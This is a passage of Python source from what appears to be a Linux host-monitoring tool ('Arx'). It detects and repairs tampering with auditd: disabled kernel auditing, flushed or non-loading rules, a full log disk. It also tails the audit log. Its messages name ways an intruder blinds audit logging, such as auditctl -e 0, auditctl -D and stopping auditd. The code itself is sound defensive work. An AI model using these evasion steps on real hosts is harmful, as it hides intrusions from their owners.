    """(pid, arranque) del daemon de auditd, o None si no corre. El fichero de pid primero; si no está, lo que el
    núcleo dice que es su daemon (`auditctl -s`, pid 0 = ninguno), solo si `ask_kernel` (es un proceso)."""
    try:
        with open(AUDITD_PIDFILE, newline="\n") as f:
            ident = _proc_start(int(f.read().strip()))
        if ident:
            return ident
    except (OSError, ValueError):
        pass
    if not ask_kernel:
        return None
    out = recon._run(["auditctl", "-s"]) or ""
    m = re.search(r"^pid (\d+)", out, re.M)
    return _proc_start(int(m.group(1))) if m and m.group(1) != "0" else None


def auditd_space_findings(statvfs=os.statvfs) -> list[dict]:
    """B100: auditd ciego por el disco: lo dijo él (journal, con su `_EXE`) o está a punto (espacio libre del registro)."""
    out = []
    if _auditd_alarm:
        msg = _auditd_alarm[-1]
        _auditd_alarm.clear()
        out.append({"sev": "high", "kind": "audit_blind",
                    "fp_key": f"audit_blind|suspended|{time.strftime('%Y-%m-%d', time.gmtime())}",
                    "detail": tr("auditd stopped writing its log: {msg}", msg=msg),
                    "why": tr("with the disk of its log full, auditd suspends logging: free space there so that "
                              "authorship, canaries and denied reads are recorded again")})
    try:
        st = statvfs(AUDIT_LOG_DIR)
    except (OSError, AttributeError):
        return out
    free = st.f_bavail * st.f_frsize
    if free < AUDIT_SPACE_MIN_BYTES:
        out.append({"sev": "high", "kind": "audit_blind", "fp_key": "audit_blind|space",
                    "detail": tr("only {mb} MB left for the audit log ({path}): auditd is about to stop writing",
                                 mb=free >> 20, path=AUDIT_LOG_DIR),
                    "why": tr("auditd suspends logging when its disk fills up: free space, or move its log")})
    return out


def audit_enabled_findings(run=None) -> list[dict]:
    """A4: la auditoría del núcleo apagada con auditd en marcha (`auditctl -e 0`): se vuelve a encender y se dice. Con
    `-e 2` (inmutable) no se puede apagar; si se apagó y no se puede encender, también se dice."""
    run = run or recon._run
    out = run(["auditctl", "-s"]) or ""
    m = re.search(r"^enabled (\d)", out, re.M)
    if not m or m.group(1) != "0":
        return []
    back = run(["auditctl", "-e", "1"]) is not None and \
        bool(re.search(r"^enabled [12]\b", run(["auditctl", "-s"]) or "", re.M))
    return [{"sev": "high", "kind": "audit_blind",
             "fp_key": f"audit_blind|disabled|{time.strftime('%Y-%m-%dT%H:%M', time.gmtime())}",
             "detail": tr("auditing was switched off in the kernel (auditctl -e 0) with auditd running: switched "
                          "back on") if back else
             tr("auditing was switched off in the kernel (auditctl -e 0) and could not be switched back on"),
             "why": tr("with auditing off, nothing reaches auditd: authorship, canaries, SUID bits and denied reads "
                       "go blind while everything looks normal")}]


PROC_CMDLINE = "/proc/cmdline"
AUDIT_RULES_LOADED = "/etc/audit/audit.rules"


def _audit_off_cause() -> str | None:
    """Lo que en la configuración de esta máquina deja la auditoría del núcleo apagada al arrancar: audit=0 en la línea
    del núcleo, o un -e 0 en las reglas que carga augenrules. None si nada."""
    try:
        with open(PROC_CMDLINE, encoding="utf-8", errors="replace", newline="\n") as f:
            if "audit=0" in f.read(1 << 16).split():
                return tr("audit=0 on the kernel command line")
    except OSError:
        pass
    for path in sorted(glob.glob(f"{AUDIT_RULES_D}/*.rules")) + [AUDIT_RULES_LOADED]:
        try:
            with open(path, encoding="utf-8", errors="replace", newline="\n") as f:
                text = f.read(1 << 20)
        except OSError:
            continue
        for n, line in enumerate(text.split("\n"), 1):
            if line.split()[:2] == ["-e", "0"]:
                return tr("-e 0 in {path}, line {n}", path=path, n=n)
    return None


def audit_off_boot_findings(run=None) -> list[dict]:
    """rev auditreglas (3): la primera comprobación de este guardián, con la auditoría del núcleo apagada. Si lo pide la
    configuración (audit=0, un -e 0 en las reglas), es de quien administra: aviso alto con esa causa, y no se toca; si
    no, alguien la apagó antes de que Arx arrancase: como con Arx en marcha (se vuelve a encender y se dice)."""
    run = run or recon._run
    m = re.search(r"^enabled (\d)", run(["auditctl", "-s"]) or "", re.M)
    if not m or m.group(1) != "0":
        return []
    cause = _audit_off_cause()
    if cause is None:
        return audit_enabled_findings(run)
    return [{"sev": "high", "kind": "audit_blind", "fp_key": f"audit_blind|disabled|boot|{_boot_id()}",
             "detail": tr("auditing is off in the kernel since boot ({cause}): that is how this machine is configured, "
                          "and Arx leaves it so. If it was not you, remove it and reboot", cause=cause),
             "why": tr("with auditing off, nothing reaches auditd: authorship, canaries, SUID bits and denied reads "
                       "go blind while everything looks normal"),
             "target": {"service": "auditd", "cause": cause}}]


REVALIDATE_S = 60      # rev auditreglas (2): lo que dejó de cargar en 50-arx.rules, mirado así de a menudo
AUDIT_FIX_STATE = "audit-rules-fix.json"


def _fix_state() -> dict:
    """audit-rules-fix.json: {fixed: el fichero de una versión anterior reescrito, pending: auditd repuesto tras un
    arranque fallido, a la espera de la comprobación siguiente}. Lo de antes (solo el arreglo, sin claves), como fixed."""
    raw = config.read_json(config.state_dir() / AUDIT_FIX_STATE, {}) or {}
    if not isinstance(raw, dict):
        return {}
    return raw if ("fixed" in raw or "pending" in raw) else ({"fixed": raw} if raw else {})


@serialized("audit_rules_fix")
def _fix_state_update(**kw) -> None:
    """Cambia una parte del estado (None la quita), con su cerrojo: lo escriben la instalación y el guardián."""
    st = _fix_state()
    for k, v in kw.items():
        if v is None:
            st.pop(k, None)
        else:
            st[k] = v
    config.write_json(config.state_dir() / AUDIT_FIX_STATE, st)


def revalidate_persisted(now: float | None = None) -> list[dict]:
    """rev auditreglas (2): una regla de 50-arx.rules que cargaba y ya no (su carpeta se borró, un núcleo o un audit
    nuevos sin esa llamada) se quita del fichero ahora, antes del próximo arranque, y se dice una vez."""
    from arx.modules import auditrules
    now = time.monotonic() if now is None else now
    last = _audit_watch.get("revalidated")
    if last is not None and 0 <= now - last < REVALIDATE_S:
        return []
    _audit_watch["revalidated"] = now
    if not _is_root():
        return []
    out = foreign_rules_findings()
    bad = auditrules.file_problems(ARX_AUDIT_RULES) if os.path.exists(ARX_AUDIT_RULES) else []
    if not bad:
        return out
    persist_audit_rules()
    left = auditrules.file_problems(ARX_AUDIT_RULES)
    first = bad[0]
    return out + [{"sev": "med" if left else "low", "kind": "audit_rules_unfit",
             "detail": tr("{n} of Arx's audit rules for the next boot no longer load on this machine ({why}: {rule}): "
                          "rewritten without them", n=len(bad), why=auditrules.problem_text(first[2]),
                          rule=redact.cut(" ".join(first[1]), 160, show=True)) if not left else
             tr("{n} of Arx's audit rules for the next boot no longer load on this machine ({why}: {rule}) and the file "
                "could not be rewritten", n=len(left), why=auditrules.problem_text(left[0][2]),
                rule=redact.cut(" ".join(left[0][1]), 160, show=True)),
             "why": tr("a rule that does not load makes augenrules fail at boot, and with audit 4 auditd then does not "
                       "start"),
             "target": {"path": ARX_AUDIT_RULES}, "fp_key": f"audit_rules_unfit|{' '.join(first[1])}"}]


FOREIGN_SURE = ("syscall", "folder")   # lo que con certeza no carga (no lo que Arx no sabe leer)
AUDIT_MAJOR_TTL_S = 3600.0
FOREIGN_LISTED = 3


def audit_major(now: float | None = None) -> int | None:
    """La versión mayor de audit (auditctl -v), una vez por hora. Con audit 4 (audit-rules.service), una regla que no
    carga deja auditd sin arrancar; con las de antes, solo esa regla (y, sin -c, las que la siguen) no se carga."""
    now = time.monotonic() if now is None else now
    hit = _audit_watch.get("audit_major")
    if hit is not None and 0 <= now - hit[0] < AUDIT_MAJOR_TTL_S:
        return hit[1]
    exe, major = runcmd.tool("auditctl"), None
    if exe:
        try:
            r = runcmd.run([exe, "-v"], capture_output=True, text=True, timeout=5)
            m = re.search(r"version (\d+)\.", f"{getattr(r, 'stdout', '') or ''} {getattr(r, 'stderr', '') or ''}")
            major = int(m.group(1)) if m else None
        except (OSError, subprocess.SubprocessError, ValueError):
            major = None
    _audit_watch["audit_major"] = (now, major)
    return major


def boot_effect_text(major: int | None = None) -> str:
    """Lo que hace al próximo arranque una regla que no carga, según la versión de audit de aquí."""
    major = audit_major() if major is None else major
    if major is None:
        return tr("with audit 4 or later, auditd will not start at the next boot; with older ones, that rule does not "
                  "load")
    if major >= 4:
        return tr("auditd will not start at the next boot (audit {v})", v=major)
    return tr("that rule will not load at the next boot, nor, without -c, the ones after it; auditd does start "
              "(audit {v})", v=major)


def _rules_order() -> list[str]:
    """Los ficheros de rules.d en el orden en que augenrules los junta."""
    return sorted(glob.glob(f"{AUDIT_RULES_D}/*.rules"))


def _ignore_marks(order: list[str]) -> tuple[int, int] | None:
    """(fichero, línea) del primer «-i» (ignorar errores) del conjunto que carga augenrules, por su posición; None si
    no hay. Con «-i», auditctl sale bien aunque una regla de después no cargue: no es un fallo de arranque."""
    for i, path in enumerate(order):
        try:
            with open(path, encoding="utf-8", errors="replace", newline="\n") as f:
                text = f.read(1 << 20)
        except OSError:
            continue
        for n, line in enumerate(text.split("\n"), 1):
            if line.split() == ["-i"]:
                return (i, n)
    return None


def rule_problems_everywhere() -> list[dict]:
    """rev auditreglas (B5, remates 1 y 2): las reglas de rules.d que con certeza no cargan aquí, de Arx y ajenas:
    [{path, line, rule, problem, ours, ignored}]; `ignored`: hay un «-i» antes en el conjunto (no impide arrancar)."""
    from arx.modules import auditrules
    order = _rules_order()
    if ARX_AUDIT_RULES not in order and os.path.exists(ARX_AUDIT_RULES):
        order = sorted(order + [ARX_AUDIT_RULES])
    ign = _ignore_marks(order)
    out = []
    for i, path in enumerate(order):
        ours = os.path.abspath(path) == os.path.abspath(ARX_AUDIT_RULES)
        for n, rule, p in auditrules.file_problems(path):
            if ours or p[0] in FOREIGN_SURE:
                out.append({"path": path, "line": n, "rule": rule, "problem": p, "ours": ours,
                            "ignored": ign is not None and (i, n) > ign})
    return out


def foreign_rule_problems(include_ignored: bool = False) -> list[tuple[str, int, list[str], tuple]]:
    """rev auditreglas (B5): [(fichero, línea, regla, problema)] de las reglas de los OTROS ficheros de rules.d que con
    certeza no cargan aquí (una llamada que no existe en su arquitectura, una carpeta que no está), sin las que un «-i»
    de antes deja pasar (salvo `include_ignored`). Arx no las toca."""
    return [(x["path"], x["line"], x["rule"], x["problem"]) for x in rule_problems_everywhere()
            if not x["ours"] and (include_ignored or not x["ignored"])]


def foreign_rules_findings() -> list[dict]:
    """B5 (remate 1): una regla ajena que no carga también deja sin auditd al próximo arranque (con audit 4). No se toca:
    se dice antes, un aviso por fichero, con cuántas y las primeras (línea y regla), y otro solo si aparecen nuevas."""
    from arx.modules import auditrules
    told = _audit_watch.setdefault("foreign_told", {})
    by: dict[str, list] = {}
    for path, n, rule, p in foreign_rule_problems():
        by.setdefault(path, []).append((n, rule, p))
    major = audit_major() if by else None
    out = []
    for path, items in by.items():
        texts = {" ".join(r) for _n, r, _p in items}
        new = texts - told.get(path, set())
        if not new:
            continue
        told[path] = told.get(path, set()) | texts
        first = [x for x in items if " ".join(x[1]) in new][:FOREIGN_LISTED]
        listed = "; ".join(tr("line {n}: {why} ({rule})", n=n, why=auditrules.problem_text(p),
                              rule=redact.cut(" ".join(rule), 120, show=True)) for n, rule, p in first)
        more = len(new) - len(first)
        out.append({"sev": "low" if major is not None and major < 4 else "med", "kind": "audit_rules_unfit",
                    "detail": tr("{path}: {k} rule(s) that do not load on this machine ({listed}{more}); {effect}. Arx "
                                 "does not touch other rules: fix or remove them", path=path, k=len(items),
                                 listed=listed, more=tr(" and {k} more", k=more) if more > 0 else "",
                                 effect=boot_effect_text(major)),
                    "why": tr("a rule that does not load makes augenrules fail at boot, and with audit 4 auditd then "
                              "does not start"),
                    "target": {"path": path, "lines": [n for n, _r, _p in first], "n": len(items), "ours": False},
                    "fp_key": "audit_rules_unfit|" + path + "|" +
                              hashlib.sha256(os.fsencode("\n".join(sorted(told[path])))).hexdigest()[:16]})
    return out


def _unit_journal(unit: str, n: int = 40) -> list[str]:
    """Las líneas de error de una unidad en este arranque (journalctl), sin lo que no se puede mostrar."""
    try:
        r = runcmd.run(["journalctl", "-b", "-u", unit, "-o", "cat", "--no-pager", "-n", str(n)], capture_output=True,
                       text=True, timeout=10)
    except (OSError, subprocess.SubprocessError):
        return []
    lines = [ln.strip() for ln in textlines(str(r.stdout or "")) if ln.strip()]
    return [redact.cut(ln, 200, show=True) for ln in lines
            if re.search(r"error|unknown|invalid|failed|no such|not supported", ln, re.I)][:6]


AUDITD_UNITS = ("auditd.service", "audit-rules.service")
BOOTING = ("initializing", "starting")


def _boot_cause(sd, has_rules_unit: bool, unit: dict) -> str:
    cause = (_unit_journal("audit-rules.service") if has_rules_unit else []) or _unit_journal("auditd.service")
    return "; ".join(cause) or tr("{unit}: {state}", unit="auditd.service",
                                  state=str(unit.get("Result") or unit.get("ActiveState") or "?"))


def _boot_finding(detail: str, ours: bool, started: bool, sev: str = "high") -> dict:
    return {"sev": sev, "kind": "audit_blind", "fp_key": f"audit_blind|boot|{_boot_id()}", "detail": detail,
            "why": tr("without auditd nothing reaches the audit log: authorship, canaries, SUID bits and denied reads "
                      "go blind while everything else looks normal"),
            "target": {"service": "auditd", "ours": ours, "started": started}}


def auditd_boot_findings(sd=None, now: float | None = None) -> list[dict]:
    """rev auditreglas (3): auditd no corre y este guardián nunca lo vio en marcha. Con su unidad habilitada, sin
    trabajos pendientes de auditd ni de audit-rules y con el sistema ya arrancado, dos comprobaciones seguidas (como
    en la caída normal): no arrancó. Falle por sí mismo (failed) o por una dependencia (inactive, Result=success), la
    causa exacta es lo que dijeron audit-rules.service o auditd.service en este arranque. Si son las reglas de Arx (las
    de ahora, o las que dejó una versión anterior y Arx ya reescribió), se reescribe el fichero y se piden audit-rules y
    auditd, sin esperar: el aviso sale en la comprobación siguiente (_boot_result), con si arrancó. Una vez por
    arranque."""
    from arx.modules import auditrules
    w = _audit_watch
    if w.get("boot_told") == _boot_id():
        return []
    if sd is None:
        from arx import sdbus as sd
    unit = sd.show("auditd.service", ("UnitFileState", "ActiveState", "Result")) or {}
    if str(unit.get("UnitFileState") or "") not in ("enabled", "enabled-runtime", "static", "alias", "indirect") or \
            str(unit.get("ActiveState") or "") in ("active", "activating", "reloading", "deactivating"):
        w["boot_down_n"] = 0   # no habilitado (decisión de quien administra: doctor lo dice) o en marcha
        return []
    jobs = sd.list_jobs()
    if jobs is None or any(u in AUDITD_UNITS for u, _t in jobs) or (sd.system_state() or "") in BOOTING:
        w["boot_down_n"] = 0   # aún en la cola del arranque, o instalándose (apt lo habilita antes de arrancarlo)
        return []
    w["boot_down_n"] = w.get("boot_down_n", 0) + 1
    if w["boot_down_n"] < AUDITD_DOWN_CHECKS:
        return []
    w["boot_told"] = _boot_id()
    rules = sd.show("audit-rules.service", ("LoadState", "ActiveState", "Result")) or {}
    has_rules_unit = str(rules.get("LoadState") or "") == "loaded"
    cause = _boot_cause(sd, has_rules_unit, unit)
    now_bad = auditrules.file_problems(ARX_AUDIT_RULES) if os.path.exists(ARX_AUDIT_RULES) else []
    fixed = w.get("fixed_file") or _fix_state().get("fixed") or {}
    if not (now_bad or fixed.get("boot") == _boot_id()):
        from arx.modules import bootlock
        boxed = any(os.path.exists(p) for p in bootlock.CONTAINER_MARKS)   # un contenedor sin auditoría propia
        return [_boot_finding(tr("auditd did not start at boot: {cause}", cause=cause), False, False,
                              "med" if boxed else "high")]
    if now_bad:
        persist_audit_rules()
    if has_rules_unit:
        sd.start_unit("audit-rules.service")
    sd.start_unit("auditd.service")
    w["boot_pending"] = {"boot": _boot_id(), "cause": cause,
                         "why": fixed.get("why") or (auditrules.problem_text(now_bad[0][2]) if now_bad else "?")}
    try:   # rev auditreglas (remate 4): también si el guardián se reinicia antes de la comprobación siguiente
        _fix_state_update(pending=w["boot_pending"])
    except OSError:
        pass
    return []


def _boot_result() -> list[dict]:
    """rev auditreglas (B2): la comprobación siguiente a reponer auditd tras un arranque fallido: el aviso, con si
    arrancó."""
    p = _audit_watch.pop("boot_pending", None)
    if p is None and not _audit_watch.get("pending_read"):   # un guardián nuevo: lo que dejó el de antes, una vez
        _audit_watch["pending_read"] = True
        p = _fix_state().get("pending")
    if not p:
        return []
    try:
        _fix_state_update(pending=None)
    except OSError:
        pass
    if not isinstance(p, dict) or p.get("boot") != _boot_id():
        return []
    _audit_watch["boot_told"] = _boot_id()
    started = _auditd_identity(ask_kernel=True) is not None
    if started:
        return [_boot_finding(tr("auditd did not start at boot ({cause}); Arx's own audit rules were the cause ({why}): "
                                 "rewritten for this machine, and auditd is running again", cause=p["cause"],
                                 why=p["why"]), True, True)]
    return [_boot_finding(tr("auditd did not start at boot ({cause}); Arx's own audit rules were the cause and were "
                             "rewritten, but auditd still does not start:  sudo systemctl status audit-rules auditd",
                             cause=p["cause"]), True, False)]


def audit_rules_check(canary_paths=None, now: float | None = None) -> list[dict]:
    """Repone las reglas de Arx si auditd las perdió, y lo avisa. `canary_paths` se pide solo si hace falta."""
    w, mono = _audit_watch, time.monotonic() if now is None else now
    if w["disabled"] or not (_is_root() and runcmd.tool("auditctl")):
        return []
    out = auditd_space_findings() + _boot_result()   # B2: lo repuesto tras arrancar, visto ahora
    return out + audit_rules_check_inner(canary_paths, mono, w)


def audit_rules_check_inner(canary_paths, mono: float, w: dict) -> list[dict]:
    # sin fichero de pid, preguntar al núcleo es un proceso: como mucho cada AUDIT_RULES_CHECK_S (LXC: 0,07 % → ~0)
    ask = w["kernel_at"] is None or mono - w["kernel_at"] >= AUDITD_ASK_S
    ident = _auditd_identity(ask_kernel=ask)
    if ident is None and ask:
        w["kernel_at"] = mono
    if ident is None and not ask:
        return []  # sin saberlo todavía: se decide en la próxima pregunta al núcleo
    if ident is None:  # parado: dos comprobaciones seguidas (un reinicio del paquete dura menos de un barrido)
        if not w["seen"]:
            # nunca estuvo en marcha con este guardián: si su unidad está habilitada, no arrancó (rev auditreglas, 3:
            # el aviso de auditoría ciega esperaba a verlo en marcha una vez, y tras un arranque fallido no lo veía)
            return auditd_boot_findings()
        w["down_n"] += 1
        w["down_since"] = w["down_since"] or time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime())
        if w["down_n"] != AUDITD_DOWN_CHECKS:
            return []
        return [{"sev": "high", "kind": "audit_blind", "fp_key": f"audit_blind|down|{w['down_since']}",
                 "detail": tr("auditd is not running: start it and Arx also sees writes to identity files, "
                              "canaries, denied reads and who wrote what"),
                 "why": tr("stopping auditd is a classic step to blind a host; it can also be an admin")}]
    first, was_down = w["checked"] is None, w["down_n"] > 0
    restarted = w["ident"] is not None and ident != w["ident"]
    w.update(ident=ident, down_n=0, down_since=None, seen=True)
    from arx.modules import auditmute, auditwake
    removed = auditwake.take_rules_removed()   # alguien borró reglas de Arx, o puso otras: se comprueba ya, no al sondeo
    off = auditwake.take_audit_off()           # o apagó la auditoría del núcleo (auditctl -e 0)
    if not (first or restarted or was_down or removed or off or mono - w["checked"] >= AUDIT_RULES_CHECK_S):
        # G-N6: si al arrancar no se pudieron cargar, se dice ya, no al sondeo; y lo persistente, cada REVALIDATE_S
        return _rules_missing_finding() + revalidate_persisted(mono)
    w["checked"] = mono
    # rev auditreglas (3): también en la primera, la de tras arrancar, con su causa si la pide la configuración
    switched = audit_off_boot_findings() if first else audit_enabled_findings()
    switched += revalidate_persisted(mono)
    if restarted or was_down:   # otro auditd: lo que no cargaba puede cargar ahora
        w.pop("unloadable", None)
    try:
        added = _load_audit_rules(canary_paths() if callable(canary_paths) else canary_paths)
    except (OSError, subprocess.SubprocessError):
        return switched + _rules_missing_finding()
    try:
        auditmute.look()
    except Exception as _err:  # noqa: BLE001 - se mira otra vez en la comprobación siguiente
        vitals.swallowed("sensors.audit_rules_check_inner", _err)
    if not added or first:  # al arrancar las puso ensure_audit_rules: lo que falte entonces no es una retirada
        return switched
    if restarted or was_down:
        return switched + [{"sev": "med", "kind": "audit_blind",
                            "fp_key": f"audit_blind|restored|{ident[0]}:{ident[1]}",
                 "detail": tr("auditd restarted and dropped Arx's audit rules: {n} put back", n=added),
                 "why": tr("restarting auditd reloads its own rules and drops Arx's: a package upgrade does it, "
                           "and so does someone trying to blind Arx")}]
    return switched + [{"sev": "high", "kind": "audit_blind",
                        "fp_key": f"audit_blind|removed|{time.strftime('%Y-%m-%dT%H:%M:%SZ', time.gmtime())}",
             "detail": tr("Arx's audit rules were removed while auditd kept running: {n} put back", n=added),
             "why": tr("someone flushed the audit rules (auditctl -D?): an attempt to blind Arx")}]


# Lectura incremental PROPIA del log de auditd. `ausearch --checkpoint` no entrega los eventos nuevos en auditd 4.0
# (Debian 13, medido: rc=1 y cero líneas con los eventos ya escritos en el log), y Arx dejaba de ver las tres claves.
# Se sigue el fichero por dispositivo+inodo+desplazamiento, como el JSONL de Falco, y se sobrevive a su rotación.
AUDIT_CONF = "/etc/audit/auditd.conf"
AUDIT_LOG = "/var/log/audit/audit.log"
AUDIT_TAIL_STATE = "audit-tail.json"
AUDIT_KEYS = ("arx_ident", "arx_canary", DENIED_KEY, CFG_KEY, PTRACE_KEY, PRIVBIT_KEY,
              "arx_procmem", "arx_userns")   # 0.1.2 · cobertura-kernel (kcover)
CANARYKEY_KEY = "arx_canarykey"   # 0.1.2 · canarios (R5): quién lee la llave de los cebos con eco (no la exige doctor)
_WRITER_KEYS = ("arx_ident", CFG_KEY)  # las que dicen quién escribió un fichero vigilado
AUDIT_READ_MAX = 8 << 20   # por barrido: un atasco se drena en varios barridos, no se salta
AUDIT_QUEUE_MAX = 200      # los arranques y los cambios de sesión que kcover guarda de un barrido a otro
AUDIT_PENDING_MAX = 4000   # eventos pendientes por clave: más de lo que trae un barrido; lo que no quepa se cuenta y se dice
AUDIT_YOUNG_S = 2.0        # el último evento del fichero, si es así de reciente, puede estar a medio escribir
_AUDIT_EVENT = re.compile(r"msg=audit\(([\d.]+):(\d+)\)")
_AUDIT_KEY = re.compile(r' key="([^"]*)"')
_audit_pending: dict[str, list[list[str]]] = {}
_audit_dropped = 0         # los que no cupieron desde que arrancó: guard lo compara en cada barrido (sensor_loss)


def _audit_queue(key: str, events: list[list[str]]) -> None:
    """Encola eventos de una clave. Si no caben, salen los más viejos y se cuentan."""
    global _audit_dropped
    queue = _audit_pending.setdefault(key, [])
    queue.extend(events)
    over = len(queue) - AUDIT_PENDING_MAX
    if over > 0:
        _audit_dropped += over
        del queue[:over]


def audit_dropped() -> int:
    return _audit_dropped


_audit_conf: dict = {"sig": None, "log": None}   # el fichero que dice auditd.conf, mientras auditd.conf sea el mismo
_audit_seen: dict = {"key": None, "until": None}   # el log y el cursor como quedaron tras la última lectura


def _audit_log_path() -> str:
    try:
        sig = (AUDIT_CONF, statsig.sig(os.stat(AUDIT_CONF)))
        if sig == _audit_conf["sig"]:
            return _audit_conf["log"]
    except OSError:
        return AUDIT_LOG
    found = AUDIT_LOG
    try:
        with open(AUDIT_CONF, encoding="utf-8", errors="replace", newline="\n") as f:
            for line in f:
                name, sep, value = line.partition("=")
                if sep and name.strip() == "log_file" and value.strip():
                    found = value.strip()
                    break
    except OSError:
        return AUDIT_LOG
    _audit_conf.update(sig=sig, log=found)
    return found


def _audit_mark(path: str) -> tuple | None:
    """Cómo están el log y el cursor guardado. Con cada línea nueva cambia el tamaño del log; al rotar, su inodo."""
    try:
        st, cur = os.stat(path), os.stat(config.state_dir() / AUDIT_TAIL_STATE)
    except OSError:
        return None
    return (path, st.st_dev, st.st_ino, st.st_size, st.st_mtime_ns, cur.st_dev, cur.st_ino, cur.st_size, cur.st_mtime_ns)


def _audit_save(dev: int, ino: int, off: int, handle: dict | None = None, tail: str | None = None) -> None:
    """Revisión 0.1.2, 04-B8: con un `.tmp` de nombre fijo, dos escritores a la vez se pisaban el temporal, y sin fsync
    un corte podía dejar un fichero vacío (y releer el log de auditd desde el principio). Como el resto del estado."""
    try:
        config.write_json(config.state_dir() / AUDIT_TAIL_STATE, {"dev": dev, "ino": ino, "off": off,
                                                                   **({"handle": handle} if handle else {}),
                                                                   **({"tail": tail} if tail else {})}, soft=True)
    except OSError:
        pass


def _audit_poll(now: float | None = None) -> None:
    """Lee lo que auditd ha añadido desde la vez anterior y encola los eventos de las claves de Arx. El primer
    barrido solo fija el punto de partida (no re-emite la historia). Lo llaman varios detectores en cada barrido: sin
    una línea nueva desde la última lectura, no hay nada que leer (salvo el último evento, si se dejó para luego)."""
    path = _audit_log_path()
    clock = time.time() if now is None else now
    mark = _audit_mark(path)
    if mark is not None and mark == _audit_seen["key"] and (_audit_seen["until"] is None or
                                                            0 <= _audit_seen["until"] - clock <= AUDIT_YOUNG_S):
        return
    _audit_seen["key"] = None
    left = _audit_read(path, clock)
    if left is not False:
        # el log, como estaba ANTES de leerlo: lo que llegó mientras tanto cuenta como nuevo
        after = _audit_mark(path)
        if mark is not None and after is not None:
            _audit_seen.update(key=mark[:5] + after[5:], until=left)


def _audit_read(path: str, now: float) -> float | None | bool:
    """La lectura. None: no queda nada; un instante: el último evento se deja hasta entonces; False: no se sabe o hay más."""
    try:
        st = os.stat(path)
    except OSError:
        return False
    try:
        cur = json.loads(textread((config.state_dir() / AUDIT_TAIL_STATE)))
        cur = {"dev": int(cur["dev"]), "ino": int(cur["ino"]), "off": int(cur["off"]), "handle": cur.get("handle"),
               "tail": cur.get("tail")}
    except (OSError, ValueError, TypeError, KeyError):
        for old in config.state_dir().glob("ausearch-*.ckpt"):  # los checkpoints de ausearch ya no se usan
            treeops.remove(old)
        _audit_save(st.st_dev, st.st_ino, st.st_size, sameinode.handle(path), sameinode.tail(path, st.st_size))
        return False
    saved, off = tuple(cur.values()), cur["off"]
    segments = []  # (ruta, desde, ¿es el fichero vivo?)
    if sameinode.same_log(path, st, cur):
        segments.append((path, off if off <= st.st_size else 0, True))  # más corto: lo truncaron, desde el principio
    else:  # rotado: lo que faltaba por leer sigue en el fichero anterior
        try:
            old = os.stat(path + ".1")
            if sameinode.same_log(path + ".1", old, cur):
                segments.append((path + ".1", min(off, old.st_size), False))
        except OSError:
            pass
        segments.append((path, 0, True))
    budget, lines, state, left = AUDIT_READ_MAX, [], None, False
    for seg_path, start, live in segments:
        try:
            with open(seg_path, "rb") as f:
                f.seek(start)
                data = f.read(budget)
                fst, handle = os.fstat(f.fileno()), sameinode.handle(f.fileno())
                older = sameinode.before(f.fileno(), start)
        except OSError:
            left = False   # este queda por leer: en la llamada siguiente
            break
        budget -= len(data)
        at_end = start + len(data) >= fst.st_size
        used = len(data) if at_end and not live else data.rfind(b"\n") + 1  # en el vivo, la línea a medias espera
        pos, seg_lines = start, []
        for raw in data[:used].split(b"\n")[:-1] if used else []:
            seg_lines.append((pos, raw.decode("utf-8", "replace")))
            pos += len(raw) + 1
        if not live and used and not data[:used].endswith(b"\n"):  # fichero rotado sin salto final
            seg_lines.append((pos, data[pos - start:used].decode("utf-8", "replace")))
        end = start + used
        m = _AUDIT_EVENT.search(seg_lines[-1][1]) if seg_lines and (live or not at_end) else None
        if m:  # el último evento puede estar incompleto: recién escrito, o cortado por el presupuesto de lectura
            first = next(i for i, (_, text) in enumerate(seg_lines) if m.group(0) in text)
            young = live and at_end and now - float(m.group(1)) < AUDIT_YOUNG_S
            if young or (not at_end and first > 0):  # se relee entero en el barrido siguiente
                end = seg_lines[first][0]
                seg_lines = seg_lines[:first]
        lines += [text for _, text in seg_lines]
        state = (fst.st_dev, fst.st_ino, end, handle, sameinode.brief(older + data[:end - start]))
        if not at_end or budget <= 0:
            left = False
            break
        # queda todo leído, o el último evento (hasta que deje de ser reciente), o una línea a medio escribir
        left = None if end == start + len(data) else float(m.group(1)) + AUDIT_YOUNG_S if m and young else False
    if state is None:
        return False
    keyed: dict[str, str] = {}
    logins: dict[str, list[str]] = {}
    units: list[list[str]] = []
    set_ids: set[str] = set()   # 0.1.3: the events that put a set-uid or set-gid bit with a key that is not its own
    if any(text.startswith("type=SOFTWARE_UPDATE") for text in lines):
        from arx.modules import pkgtx  # perezoso: pkgtx importa este módulo
        try:
            pkgtx.note_rpm_ops(lines)  # W9: las transacciones de rpm (dnf4, dnf5, rpm), por su plugin de auditoría
        except Exception as _err:  # noqa: BLE001 - una línea rara no para la lectura del resto
            vitals.swallowed("sensors._audit_read", _err)
            pass
    for text in lines:
        if text.startswith("type=SYSCALL") and ' key="arx_' in text:
            k, e = _AUDIT_KEY.search(text), _AUDIT_EVENT.search(text)
            if k and e and (k.group(1) in AUDIT_KEYS or k.group(1) in (CANARYKEY_KEY, PKG_KEY, EXEC_KEY)):
                keyed[e.group(0)] = k.group(1)
                if k.group(1) != PRIVBIT_KEY and setid.MAY_BE.match(text):
                    set_ids.add(e.group(0))
        elif text.startswith("type=SYSCALL"):   # 0.1.3: the key of another rule, or none
            if setid.MAY_BE.match(text) and (e := _AUDIT_EVENT.search(text)):
                set_ids.add(e.group(0))
        elif text.startswith("type=LOGIN "):   # 0.1.2 · cobertura-kernel (S5): quién cambia un loginuid (sin regla)
            # H9 (campo rc3): con el SYSCALL de su mismo evento (el `exe` lo pone el núcleo en ese instante); solo el
            # LOGIN, de un cron o un sshd que ya habían salido salía «?»
            e = _AUDIT_EVENT.search(text)
            if e:
                logins[e.group(0)] = [text]
        elif text.startswith(_ACTION_PREFIXES):   # 0.1.3 (F2): sudo, su, the account tools and rpm
            rec = _user_record(text)
            if rec is not None:
                _queue_action(rec)
        elif text.startswith("type=SERVICE_START ") and " pid=1 " in text and ("'unit=user@" in text or "'unit=run-p" in text):
            # 0.1.2: qué sesiones de systemd arrancó PID 1 (kcover.unit_starts)
            units.append([text])
    if units:
        _audit_queue("arx_units", units)
    if logins:
        for text in lines:
            e = _AUDIT_EVENT.search(text) if text.startswith("type=SYSCALL") else None
            if e and e.group(0) in logins:
                logins[e.group(0)].append(text)
        _audit_queue("arx_login", list(logins.values()))
        for ev in logins.values():   # 0.1.3 (F2): a loginuid changed by root, and the sessions of cron and atd
            rec = _login_record(ev)
            if rec is not None:
                _queue_action(rec)
    if keyed or set_ids:
        grouped: dict[str, list[str]] = {}
        for text in lines:
            e = _AUDIT_EVENT.search(text)
